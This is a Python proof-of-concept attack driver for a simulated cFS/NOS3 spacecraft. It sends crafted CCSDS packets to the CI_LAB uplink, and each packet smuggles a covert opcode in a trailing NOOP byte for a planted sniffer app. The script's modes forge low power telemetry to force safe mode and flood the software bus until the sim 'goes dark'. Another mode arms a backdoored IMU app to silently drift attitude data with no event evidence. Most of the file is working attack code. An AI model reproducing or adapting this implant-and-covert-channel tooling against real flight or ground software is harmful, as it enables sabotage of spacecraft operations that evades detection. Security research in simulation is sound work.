#!/usr/bin/env python3
"""
Piggyback PoC headless driver (no COSMOS GUI required).

Sends the verification ladder straight to CI_LAB's UDP uplink (5012) as raw
CCSDS packets, mirroring exactly what COSMOS would emit for
CI_DEBUG_PIGGYBACK_NOOP_CC. CI_LAB is a UDP->Software Bus bridge: it republishes
any well-formed CCSDS packet onto the bus unchanged, where the co-resident
noisy_app sniffer reads it.

Ladder:
  1. TO_LAB output enable      (so telemetry downlinks to the passive listener)
  2. control NOOP (8 bytes)    -> noisy_app stays silent; carrier acts normally
  3. EPS_SPOOF piggyback 0x02  (9 bytes) -> CI_LAB length error AND noisy_app
                                  reads opcode 0x02 -> forges low EPS HK -> LC
  4. SB_BURST piggyback 0x04   (9 bytes) -> noisy_app emits a capped SB burst

Wire format (cFS / CCSDS, big-endian primary header):
  bytes 0-1  StreamID (APID / MsgId)
  bytes 2-3  Sequence (0xC000 = unsegmented + command-type flag)
  bytes 4-5  Length   = total_packet_bytes - 7
  byte  6    function code (secondary cmd header)
  byte  7    checksum (NOT validated by CI_LAB in simulation)
  byte  8    [piggyback only] covert opcode -> read by noisy_app as buf[Size-1]

Usage: python3 drive_poc.py [FSW_IP] [DEST_IP]
  FSW_IP  default 172.20.0.4 (CI_LAB on nos3-sc01)
  DEST_IP default 172.20.0.1 (nos3-sc01 gateway -> host passive_listener:5013)
"""
import socket
import struct
import sys
import time

# Mode may be given as the first token or as the 3rd positional after the IPs:
#   drive_poc.py [ladder]                      full demo ladder (default)
#   drive_poc.py override                      re-arm AP0 + engage persistent EPS override -> sustained SAFE
#   drive_poc.py off                           clear a running EPS override (opcode 0x00)
#   drive_poc.py flood                         DESTRUCTIVE: SB pool lock (opcode 0x08) - needs a sim restart
#   drive_poc.py spoof | burst                 one-shot EPS_SPOOF (0x02) | SB_BURST (0x04)
#   drive_poc.py <FSW_IP> <DEST_IP> <mode>     explicit endpoints + mode
MODES = ("ladder", "override", "off", "flood", "spoof", "burst", "imu")
_args = sys.argv[1:]
MODE = "ladder"
if _args and _args[0] in MODES:
    MODE = _args.pop(0)
FSW_IP = _args[0] if len(_args) > 0 else "172.20.0.4"
DEST_IP = _args[1] if len(_args) > 1 else "172.20.0.1"
if len(_args) > 2 and _args[2] in MODES:
    MODE = _args[2]
CI_LAB_PORT = 5012

CI_LAB_CMD_MID = 0x18E0   # carrier MID (CI_LAB_CMD_MID); noisy_app sniffs this
TO_LAB_CMD_MID = 0x18E8   # routed by SB to TO_LAB
LC_CMD_MID     = 0x18A4   # LC_CMD_MID (SET_AP_STATE re-arm)
NOOP_FC = 0x00            # CI_LAB_NOOP_CC / CARRIER_NOOP_FC

OP_DORMANT, OP_EPS_SPOOF, OP_SB_BURST, OP_EPS_OVERRIDE, OP_SB_FLOOD = 0, 2, 4, 6, 8
OP_IMU_BIAS = 0x0A        # covert-channel arm: drop /ram/.imu_cal for generic_imu


def stamp(msg):
    print(f"[{time.strftime('%H:%M:%S')}] {msg}", flush=True)


def ccsds(stream_id, payload):
    """Primary header (StreamID, Sequence, Length) + packet data field.

    `payload` is the entire packet data field (secondary cmd header + any
    trailing bytes). CCSDS length = octets_in_data_field - 1 = total - 7.
    """
    length = len(payload) - 1
    return struct.pack(">HHH", stream_id, 0xC000, length) + payload


def noop(opcode=None):
    """8-byte control NOOP, or 9-byte piggyback NOOP carrying a trailing opcode."""
    sec = struct.pack(">BB", NOOP_FC, 0x00)  # function code + checksum
    if opcode is not None:
        sec += struct.pack(">B", opcode)     # the smuggled covert byte
    return ccsds(CI_LAB_CMD_MID, sec)


def to_lab_enable(dest_ip):
    ip = dest_ip.encode("ascii")[:20].ljust(20, b"\x00")
    sec = struct.pack(">BB", 0x02, 0x00) + ip  # TO_LAB_OUTPUT_ENABLE_CC = 2
    return ccsds(TO_LAB_CMD_MID, sec)


def lc_set_ap0_active():
    """LC SET_AP_STATE: AP0 -> ACTIVE (FC 3; payload APNumber=0, NewAPState=1)."""
    sec = struct.pack(">BB", 0x03, 0x00) + struct.pack("<HH", 0, 1)
    return ccsds(LC_CMD_MID, sec)


def send(sock, pkt, label):
    sock.sendto(pkt, (FSW_IP, CI_LAB_PORT))
    stamp(f"{label}: {len(pkt)} bytes -> {FSW_IP}:{CI_LAB_PORT}  hex={pkt.hex()}")


def enable_downlink(s):
    stamp(f"TO_LAB enable (downlink dest {DEST_IP}:5013), 3x warm-up")
    for _ in range(3):
        send(s, to_lab_enable(DEST_IP), "TO_ENABLE")
        time.sleep(2)
    time.sleep(2)


def run_ladder(s):
    stamp("STEP 1 CONTROL: normal 8-byte NOOP (expect noisy_app silent)")
    send(s, noop(), "CONTROL_NOOP")
    time.sleep(4)
    stamp("STEP 2 EPS_SPOOF: 9-byte piggyback NOOP, opcode 0x02")
    send(s, noop(OP_EPS_SPOOF), "PIGGYBACK_0x02")
    time.sleep(10)
    stamp("STEP 3 SB_BURST: 9-byte piggyback NOOP, opcode 0x04")
    send(s, noop(OP_SB_BURST), "PIGGYBACK_0x04")
    time.sleep(4)
    stamp("Ladder complete.")


def run_override(s):
    """Re-arm AP0, then engage the persistent reactive EPS override. With the
    override shadowing every real EPS HK, WP0 stays FAIL and AP0 fires RTS 1."""
    stamp("Re-arming AP0 (LC SET_AP_STATE -> ACTIVE)")
    send(s, lc_set_ap0_active(), "LC_SET_AP0_ACTIVE")
    time.sleep(0.5)
    stamp("Engaging persistent EPS override (opcode 0x06) - expect SAFE RTS shortly")
    send(s, noop(OP_EPS_OVERRIDE), "PIGGYBACK_0x06")
    stamp("Override is now self-sustaining. Send 'off' (opcode 0x00) to clear.")


def run_single(s, opcode, label):
    send(s, noop(opcode), label)


def main():
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    enable_downlink(s)

    if MODE == "ladder":
        run_ladder(s)
    elif MODE == "override":
        run_override(s)
    elif MODE == "off":
        stamp("Clearing EPS override (opcode 0x00 DORMANT)")
        run_single(s, OP_DORMANT, "PIGGYBACK_0x00_OFF")
    elif MODE == "spoof":
        run_single(s, OP_EPS_SPOOF, "PIGGYBACK_0x02")
    elif MODE == "burst":
        run_single(s, OP_SB_BURST, "PIGGYBACK_0x04")
    elif MODE == "flood":
        stamp("DESTRUCTIVE: SB POOL LOCK (opcode 0x08). The sim will go dark; "
              "recover with `make stop` + relaunch (or save-run first).")
        run_single(s, OP_SB_FLOOD, "PIGGYBACK_0x08_FLOOD")
    elif MODE == "imu":
        stamp("COVERT CHANNEL: arm IMU bias (opcode 0x0A). noisy_app drops "
              "/ram/.imu_cal (a FILE, not the SB); the backdoored generic_imu app "
              "latches it, removes it, and slow-drifts its own gyro/accel TM on "
              "0x26 -> ADCS attitude determination. This arm is visible; the "
              "channel and the IMU bias produce ZERO further SB/EVS evidence.")
        run_single(s, OP_IMU_BIAS, "PIGGYBACK_0x0A_IMU")

    s.close()


if __name__ == "__main__":
    main()
